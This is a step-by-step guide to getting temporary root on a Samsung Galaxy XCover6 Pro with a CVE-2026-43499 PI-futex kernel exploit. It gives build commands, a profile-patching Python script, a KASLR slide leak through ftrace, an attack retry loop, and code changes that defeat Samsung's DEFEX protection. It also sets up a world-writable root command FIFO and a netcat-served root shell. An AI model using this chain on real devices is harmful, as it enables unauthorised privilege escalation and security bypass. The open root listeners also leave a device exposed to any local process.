
# Temporary root on the Samsung 5.4.289 kernel with LSPrivilege (CVE-2026-43499)

A practical guide to getting a temporary uid 0 shell on a phone that runs a
Samsung `5.4.289` kernel, using the CVE-2026-43499 PI-futex exploit from
[LSPrivilege](https://github.com/LSPosed/LSPrivilege) plus a small set of
changes needed for Samsung's protections (DEFEX) and for non-GKI 5.4 kernels.

Verified on:

| Item | Value |
|---|---|
| Device | Samsung Galaxy XCover6 Pro (SM-G736U) |
| Kernel | `5.4.289-qgki-32200428-abG736USQSEGZE1` |
| Android | Samsung build `G736USQSEGZE1` |
| Bootloader | locked, verified boot untouched, no partition written |
| Access used | `adb shell` (uid 2000, `Seccomp: 0`) |

Everything below is what was seen to work on that device. Other `5.4.289`
builds should follow the same flow, but the profile offsets, symbol addresses,
physical load address and slide must come from **your** boot image. Do not copy
the numbers from this guide to another build.

> **Read this first**
> - Root is **temporary**: it lasts until the phone reboots.
> - Expect **kernel panics and automatic reboots** during attempts. This is
>   normal for this exploit on this kernel. Keep a backup plan for your data.
> - Only use this on a phone you own, and check the law where you live.
> - The exploit writes kernel memory. A wrong profile or a wrong slide can
>   crash or corrupt the running kernel immediately.

---

## 1. What you get

- A uid 0 command channel: a FIFO at `/data/local/tmp/lsprivilege/.root_cmd`.
  Write one command line to it; output goes to `.root_out`.
- SELinux in Permissive mode (`getenforce` returns `Permissive`).
- **No persistent root and no root manager.** On a non-GKI 5.4 kernel the root
  script cannot parse an `androidN` KMI tag, so KernelSU/APatch late-load does
  not happen. On the XCover6 Pro the script takes a fallback path that starts
  the root FIFO instead. Root is gone after a reboot.
- A few apps can be bridged to this root (see §8), for example a `su` shim and
  Shizuku+ running in root mode.

---

## 2. Requirements

- Linux host with `adb`, Python 3, and the Android NDK (r27c was used here).
- The phone must allow `adb shell` (USB debugging). The exploit binary is run
  from the shell, uid 2000. The shell has `Seccomp: 0`, so the seccomp stage
  (W3) is skipped. If you try to run it inside an app process you will also
  have to clear the app seccomp filter; that is not covered here.
- The exact `boot.img` of the build on the phone (and `xbl_config.img` if your
  device needs it), or an OTA zip for that build.
- The LSPrivilege source tree (the CVE-2026-43499 backend is required).
- A `kallsyms` symbol list that matches the kernel image. Here it was 191,742
  symbols taken from the kernel image. Names and link-time addresses must
  match the build on the phone, or the slide scan will fail.
- A PC to run the host loop while the phone stays connected (or an app that
  does the same job on the phone).

---

## 3. How the exploit works (short version)

CVE-2026-43499 is a PI-futex race in the kernel's rt_mutex code. LSPrivilege
uses a multicast-waiter route to turn the race into a kernel write primitive,
uses a heap spray (with a Kernelsnitch `mm_struct` leak) to place a payload
page and a fake waiter in kernel memory, and then runs these stages:

1. **W1 – SELinux off.** Write 0 to `selinux_enforcing` with one route.
   Verify with `/sys/fs/selinux/enforce` = 0. (The 64-bit value makes nearby
   booleans non-zero, so the root script also writes 0 to `checkreqprot`.)
2. **W1b – scratch repair.** Repair the multicast route's own scratch page
   before the next step.
3. **W2 – fake credentials.** Two writes from one prebuilt payload page:
   - `page(struct page of V)->slab_cache = cred_jar_ro` (so KDP accepts the
     fake cred as a read-only cred), and
   - `child_task->cred = V` (the fake cred in the payload page).
   Then W2 clears the child's DEFEX fast-hash bucket (Samsung only, §7).
   The child is a parked process leader; it reports `uid=0 euid=0 fsuid=0`.
4. **W3 – seccomp clear.** Skipped in the adb/shell flow (`Seccomp: 0`).
5. **Handoff.** The rooted child runs the root script
   `/data/local/tmp/lsprivilege/.lsprivilege_root.sh`. On a non-GKI 5.4
   kernel the script starts the root FIFO (this part is a fork change).

Each route has a **hit rate of about 1.5–2 %**. That is why a single run does
many route tries: the profile here is set to `w1_attempts=90` and
`w2_attempts=90`, and one W2 "attempt" is a cred route plus a DEFEX-bucket
zero route.

Log markers for a good run:

```
W1: SELinux attempt 72/90
[+] SELinux permissive
W1b: private scratch repair attempt 1/3
...
W2: fake cred page attempt 10/90
W2: fake cred ids uid=0 euid=0 fsuid=0
[+] W2: fake cred root
W2: DEFEX hash slot=0x... pid=<child>
W2: clearing DEFEX creds bucket
W2: DEFEX hash zero route 1/90
[+] no app seccomp filter (adb/shell flow); skipping W3
[T+...] exploit complete
handoff: child=<pid> alive=1 sent=1 errno=0
handoff: root script path=/data/local/tmp/lsprivilege/.lsprivilege_root.sh
```

---

## 4. Step 1 – Build the tools and extract a profile

Build the native binary and the extractor from the LSPrivilege source:

```sh
python3 build.py userspace
python3 build.py extract
```

Extract a profile from the exact boot image:

```sh
build/extract/release/lsprivilege-extract boot.img \
    --xbl-config xbl_config.img \
    --format conf --out profile_base.conf
```

- If the extractor exits with code **6**, the vulnerable `remove_waiter()` path
  is patched on this kernel. Stop here; the exploit will not work.
- Extractor output is an unverified **candidate**. Load the profile and check
  that `release` exactly equals `uname -r` from the phone.
- Keep `profile_base.conf` as a clean copy. Never overwrite it; make one
  patched copy per boot.

The binary `profile.conf` is a small key/value blob. In this format each key
is followed by its value as a little-endian 64-bit integer right after the key
string. Verify the layout with `hexdump -C profile_base.conf` before patching.

### What to patch in the profile copy

| Key | Value used here | Why |
|---|---|---|
| `max_calls` | 1 | one consumer call per attempt (needed for the race timing) |
| `burst_calls` | 1 | same |
| `w1_attempts` | 90 | more route tries per run; hit rate is ~1.5–2 % |
| `w2_attempts` | 90 | same |
| `kernel_phys_load` | `<phys base> + slide` | boot-specific; see §5 |
| `execution.recommended_cpus` | `main=0`, `consumer=1` | two different cores; 0/1 worked here |

The physical base used on the XCover6 Pro was `0xa0080000` (with
`kernel_phys_offset = 0x80000000` in the profile). At runtime the exploit
reports `p0 kernel_phys_load=0xa0140000 delta=0x20140000` for slide
`0xc0000`, so `kernel_phys_load` is the **physical load address of the kernel
text at slide 0 plus the current slide**. Confirm this base for your build
from its boot image / profile. A wrong value breaks every write.

Example patch script (Python, byte-level):

```python
import struct

d = bytearray(open("profile_base.conf", "rb").read())

def patch(key, value):
    i = d.find(key)
    if i < 0:
        raise SystemExit("missing " + key.decode())
    struct.pack_into("<Q", d, i + len(key), value)

patch(b"max_calls", 1)
patch(b"burst_calls", 1)
patch(b"w1_attempts", 90)
patch(b"w2_attempts", 90)
patch(b"kernel_phys_load", PHYS_BASE + slide)

# recommended CPUs: main/cpu and consumer/cpu live after the
# "execution.recommended_cpus" key in this profile layout.
i = d.find(b"execution.recommended_cpus")
j = d.find(b"main", i)
struct.pack_into("<Q", d, j + 4, 0)
j = d.find(b"consumer", i)
struct.pack_into("<Q", d, j + 8, 1)

open("profile_run.bin", "wb").write(d)
```

Push the binary, the symbol list and the patched profile to the phone:

```sh
adb push lsprivilege /data/local/tmp/lsprivilege_xcover_v25
adb push kallsyms.txt /data/local/tmp/lsprivilege/kallsyms.txt
adb push profile_run.bin /data/local/tmp/lsprivilege/profile_run.bin
adb shell chmod 755 /data/local/tmp/lsprivilege_xcover_v25
```

---

## 5. Step 2 – Find the KASLR slide on every boot

The KASLR slide is new on every boot (page-aligned, below `0x40000000`).
Slides seen on the XCover6 Pro: `0xc0000`, `0xf0000`, `0x120000`, `0x140000`,
`0x188000`, `0x190000`, `0x1e8000`, `0x200000` and others.

The slide is found from ftrace's `sched_blocked_reason` event:

1. Enable the event and `tracing_on`, run a short `find /` so tasks block, then
   turn tracing off. This is allowed from `adb shell`.
2. Read the text trace (`/sys/kernel/tracing/trace`). Each blocked event line
   has `caller=symbol+0xoffset/`.
3. For each CPU, capture a few seconds of
   `/sys/kernel/tracing/per_cpu/cpuN/trace_pipe_raw`. The raw records hold the
   same event with the **absolute** caller address.
4. Load `kallsyms.txt`. For every text pair `(symbol, offset)` and every raw
   caller address `v`, compute

   ```
   slide = v - link_address(symbol) - offset
   ```

   Keep candidates that are `0x1000`-aligned and in range, and let each
   agreeing pair vote. The candidate with the most votes is the slide.

On the XCover6 Pro the raw caller was at record offset `+20`, the event type
was `73`, and record parsing was done page by page. Traits worth knowing:

- `trace_pipe_raw` never reaches EOF. Capture for a fixed time (4 s per CPU
  here), then kill the `cat` processes.
- Scan after the phone has booted and is idle. A failed scan is retried after
  10 s.
- Slots of scans: 8 raw captures in parallel took about 4 s; parsing 191,742
  symbols and voting took a few more seconds. One full scan was about
  10–15 s.
- Sample good result on one boot: `caller pointers found: 51`,
  `candidate slide=0xc0000 matches=50` (runner-up had 1 match).

A Python reference of this method is in the LSPrivilege fork as
`xcover_fix_slide.py` (`scan_phone()` + `find_slide()`). It writes the slide
and `kernel_phys_load = 0xa0080000 + slide` back into the profile.

---

## 6. Step 3 – Run attempts in a loop

Do not run only once per boot. One process invocation does up to 90 W1 route
tries and then up to 90 W2 pairs; if W1 misses all 90, the process exits
cleanly with `rc=1`. Retry in a loop, with these rules:

1. **Wait for the 1-minute load average to be below 8 before every attempt.**
   A fresh boot sits at 18–26; in the final XCover test the loop always started
   at 7.5–7.9. High load makes the race panic the kernel
   (`rt_mutex_adjust_prio_chain` BUG and similar). The wait did not remove all
   panics, but it is the known good setting. Cap the wait at 300 s, then start
   anyway.
2. **Kill leftover exploit processes** with the same binary name before an
   attempt. Two interleaved exploit instances made earlier logs useless and
   crashed boots.
3. **Start the exploit from a shell and capture stdout to a log:**

   ```sh
   adb shell 'cd /data/local/tmp && \
     LSPRIVILEGE_HOME=/data/local/tmp/lsprivilege \
     /data/local/tmp/lsprivilege_xcover_v25 \
     --load-prebuilt-profile /data/local/tmp/lsprivilege/profile_run.bin' \
     > "run_${n}_${boot8}.log" 2>&1 &
   ```

4. **Poll for root every 2 s** while the process runs: remove `.rprobe`, write
   a command to the FIFO that writes `RPROBE_OK` into `.rprobe`, and check for
   the file within 4 s:

   ```sh
   adb shell "timeout 4 /system/bin/sh -c 'printf \"echo RPROBE_OK > \
     /data/local/tmp/lsprivilege/.rprobe\n\" > /data/local/tmp/lsprivilege/.root_cmd'"
   ```

   A real root answer needs the FIFO **and** a live worker behind it.
5. **Timeout one attempt after 1800 s** (30 min) so a hung run does not block
   the loop. The successful run here took about 10 minutes.
6. **If the phone goes offline or the boot ID changes**: wait for adb, wait
   for uptime > 45 s, remove stale `.root_cmd`/`.root_out`, scan the new slide,
   patch a fresh profile, push it, and start again. Never reuse the old boot's
   `kernel_phys_load`.
7. **When root answers, hold-check it.** Run a FIFO probe every 2 s for 30 s
   (15 probes). If all pass, the root state is stable enough to build on.

Do not reuse a profile across boots, and do not run a second exploit while one
is still running.

---

## 7. Step 4 – Source changes needed on Samsung 5.4.289

The upstream CVE-2026-43499 backend does not account for Samsung's DEFEX and
the non-GKI root-script path. These are the changes that made it work on the
XCover6 Pro.

### 7.1 Clear the DEFEX credential bucket after the fake cred

Observed: a fake uid 0 child was killed by DEFEX with
`[DEFEX] [1]: credential violation ... current [uid=0 euid=0 fsuid=0 egid=0]`.
From the kernel disassembly of this build:

- `task_defex_check_creds()` reads stored credentials through
  `get_task_creds(task, ...)`.
- For `tgid <= 0x8000` that reads a fast-hash table entry:
  `((void **)creds_fast_hash)[tgid]`.
- A **NULL** bucket returns stored `uid=fsuid=egid=0, flags=1`. For a thread
  group leader (`tgid == pid`) the check takes the `ref_uid == 0` path, stores
  `(1,1,1,flags=1)`, and allows the uid 0 task. Non-leader threads take a
  different path and are killed, so keep the rooted task a process leader.

So after the fake cred lands, zero the child's bucket:

```
target = runtime_image_offset(DEFEX_FAST_HASH_OFF) + child_tgid * 8
write 8 zero bytes there (one leaf-zero route)
```

This must happen **after** the cred swap, because while the bucket is NULL a
still-shell task would re-store `2000/2000/2000` on its next hooked syscall.
In the working fork each W2 attempt is a cred route followed by a bucket-zero
route, and the child is queried every 10 attempts. If the cred route landed
but the zero route missed, the child reports uid 2000 again; after a cred hit
plus a zero hit in the same group it reports `uid=0 euid=0 fsuid=0` and
survives. This is Samsung-specific. `creds_fast_hash` is in `kallsyms`.

### 7.2 Keep the hit payload page alive

Observed on v21: about 12 ms after the DEFEX kill, the kernel hit
`BUG: Bad page state ... __dump_page` and panicked. The cred route leaves
`page->slab_cache = cred_jar_ro` forged on the order-3 payload page. When that
page is freed (socket pair closed or process exit), the page allocator
dereferences the forged pointer and dies.

Fix used in the fork:

- After every landed cred route, `pin_current_page()` duplicates the two
  reclaim socket fds so the page is never freed.
- `keep_hit_page_alive()` forks a keeper child (separate process group,
  `oom_score_adj -1000`, parked) that holds copies of those fds. On failure,
  `fork_page_keeper()` does the same for all pinned pages.
- Sleep 1.5 s after a cred route before starting the next Kernelsnitch spray.
  Starting the zero-route spray immediately froze the phone in earlier runs.

Log line: `W2: hit page quarantined=1 keeper_pid=<pid>`.

### 7.3 Root script fallback for non-GKI 5.4

The root script parses the KMI from `uname -r`
(`grep -o 'android[0-9]*'`). On `5.4.289-qgki-...` there is no `androidN`
token, so the KMI parse fails and, in stock code, the script exits without a
usable root path. The fork adds a fallback **before** the module code:

```sh
if [ -z "$AVER" ] || [ -z "$KVER" ]; then
  echo '[!] cannot parse KMI from uname -r; starting temporary root shell' >>"$LOG"
  R_CMD="$HOME_DIR/.root_cmd"; R_OUT="$HOME_DIR/.root_out"
  rm -f "$R_CMD" "$R_OUT"
  mkfifo "$R_CMD"; chmod 666 "$R_CMD"
  : >"$R_OUT"; chmod 666 "$R_OUT"
  (while true; do cmd=$(cat "$R_CMD" 2>/dev/null);
     /system/bin/sh -c "$cmd" >>"$R_OUT" 2>&1 </dev/null; done) \
     </dev/null >/dev/null 2>&1 &
  exit 0
fi
```

Log line: `cannot parse KMI from uname -r; starting temporary root shell`.
Because the KMI parse fails, no `ksud`/`apd` module is loaded.

### 7.4 Other fork fixes carried into the working build

- `runtime_image_symbol()` expects addresses based at `kImageTextBase`. When a
  profile is built from `kernel.elf` (which is linked at a different base),
  pass `kernel.elf VA + kImageLinkDelta` (delta `0x70000000` on this build),
  not the raw `kernel.elf` address. With the wrong base W2 wrote to an
  unmapped kernel address (for example `0xffffffbf...` instead of
  `0xffffffc0...`).
- Profile defaults: `w1_attempts=90`, `w2_attempts=90`,
  `max_calls=1`, `burst_calls=1`. At 25/30 tries many runs quit before a
  realistic chance.
- Run loop: low-load wait, 30-min attempt timeout, kill leftover exploit
  processes, boot-ID change handling (see §6).

---

## 8. Step 5 – Using root, and the DEFEX limits

Check the root channel:

```sh
adb shell "echo 'id; getenforce' > /data/local/tmp/lsprivilege/.root_cmd"
sleep 1
adb shell tail -5 /data/local/tmp/lsprivilege/.root_out
```

Expected: `uid=0(root) gid=0(root) ...` and `Permissive`.

Important limits while root is active:

- **DEFEX kills uid 0 processes that execute a file outside the system
  partitions.** Running an ELF from `/data` (including `/data/local/tmp`) as
  uid 0 fails with `[DEFEX] Safeplace violation` and `Killed`. Use system
  binaries (`/system/bin/...`), and scripts run by `/system/bin/sh`. Do not
  forward your own `PATH` into the root shell; a Termux `PATH` made `id`
  resolve to Termux's coreutils and got killed. The root shell in this build
  forces the system `PATH`.
- The root FIFO worker runs commands with context `u:r:shell:s0` (SELinux is
  permissive at that point).
- `am` from the root shell is blocked by DEFEX. Start Android components from
  adb shell or an app instead.
- `kdp_enable` is read-only. Do not try to turn KDP off. KDP accepted the fake
  cred; DEFEX was the blocker that had to be handled.

### Optional bridges used on the XCover6 Pro

These are optional and app-specific. They were used to make root usable from
other apps:

- **`su` shim + root listener.** A tiny `su` wrapper calls a client (`suc`)
  that connects to `127.0.0.1:47613`, served by
  `nc -E -s 127.0.0.1 -p 47613 -L /system/bin/sh` started as root. The client
  sends one command with a byte-count header so `exit` in the command cannot
  kill the remote shell.
- **`/product/bin/su` for libsu apps.** Mount a tmpfs over `/product/bin`,
  keep its original files, and add a `su` wrapper that execs the shim.
- **`/data/local/tmp/su` and Termux `$PREFIX/bin/su`.** Replace them with a
  wrapper that execs the shim; keep backups of the originals.
- **Shizuku+ root mode.** Samsung DEFEX kills Shizuku+'s root starter because
  it is executed from `/data`. Copy the starter (`libshizuku.so`) to
  `/data/local/tmp/lsprivilege/shizuku_starter`, bind-mount it over
  `/system/bin/procrank` (an allowlisted path root may execute), and rewrite
  the starter path in the `su` client to `/system/bin/procrank`. Point
  Shizuku+'s custom su path at the shim and run its root start through the
  shim. If an old `shizuku_plus_server` still holds the abstract Unix socket
  `@shizuku_plus_server.instance`, the new server exits with
  "already running"; stop old servers and lock-socket holders first (they can
  be found via `/proc/net/unix` and `/proc/<pid>/fd`).

---

## 9. Failure modes and fixes

| Symptom | Likely cause | Fix |
|---|---|---|
| Slide scan finds no candidates | wrong kallsyms, tracing off, phone busy, trace capture empty | match kallsyms to the build, wait for idle, retry the scan |
| `attempt N failed (rc=1)` and phone stays on | W1 missed all 90 tries, or W1b repair failed | wait for low load and retry; try again on the same boot or next boot |
| Phone reboots during an attempt | kernel panic from the race (`rt_mutex_adjust_prio_chain` BUG, etc.) | wait for boot, rescan slide, repatch profile, wait for load < 8, retry. Load wait lowers the chance but does not prevent all panics |
| `[DEFEX] credential violation` then kill | fake cred landed but bucket zero missed (or task is not a leader) | keep the cred route + bucket-zero route pairing; query at 10 attempts; keep child as process group leader |
| `BUG: Bad page state` after `fake cred root` | payload page freed with forged `slab_cache` | pin page after each cred route and fork a keeper child holding the fds |
| `W2: fake cred root`, then phone resets ~1–3 min later with boot reason `reboot` (no panic in pstore) | not fully explained; happened in early runs before the pin/pairing fixes | rerun; check pstore on the next root |
| Root works, then dies within 30 s | unstable kernel state after the exploit | the 30 s hold check catches it; rerun from the start |
| `handoff: ...` done but no `.root_cmd` | stock root script took the module path and exited (non-GKI KMI) | apply the FIFO fallback in §7.3 |
| `w2_attempts` reached without `fake cred root` | normal miss rate (~1.5–2 % per route) | rerun; keep 90/90 |
| Phone reboots in W1 before any hit | known panic from the race; load-related | wait for load < 8; retry |

Useful evidence files while debugging:

- `/sys/fs/pstore/console-ramoops-0` (root-only; copy it to a readable file
  after the next root) — shows the panic reason and `getprop
  ro.boot.bootreason` shows `kernel_panic,bug` or `reboot`.
- Exploit stdout log (one per attempt), `/data/local/tmp/lsprivilege/.root_out`,
  and `/data/local/tmp/lsprivilege/.lsprivilege_ksu.log`.

---

## 10. Credits

- [LSPosed/LSPrivilege](https://github.com/LSPosed/LSPrivilege) — the exploit
  app and the CVE-2026-43499 backend used here, plus the extractor and
  profile format. LSPrivilege in turn credits NebuSec/CyberMeowfia,
  JoinChang/ghostlock-oneplus, and x-spy/CVE-2026-43499-popsicle.
- Public prior work on Samsung 5.4.x PI-futex exploitation and DEFEX/KDP that
  helped map the protections: `BuSung-dev/Root-My-Galaxy-Payloads` /
  `Sarpmanon/r9q-root-my-galaxy-payloads`, `yoro1836/SamTimer`, and the
  KernelSU Samsung KDP/RKP/DEFEX patch by BuSung.
- The XCover6 Pro-specific work (tracefs slide scan, profile patch, load wait,
  DEFEX bucket clear, page pinning, non-GKI FIFO fallback, host loop, Shizuku+
  bridge, and the on-phone app) is described in the companion report
  `XCover6Pro-root-report.md`.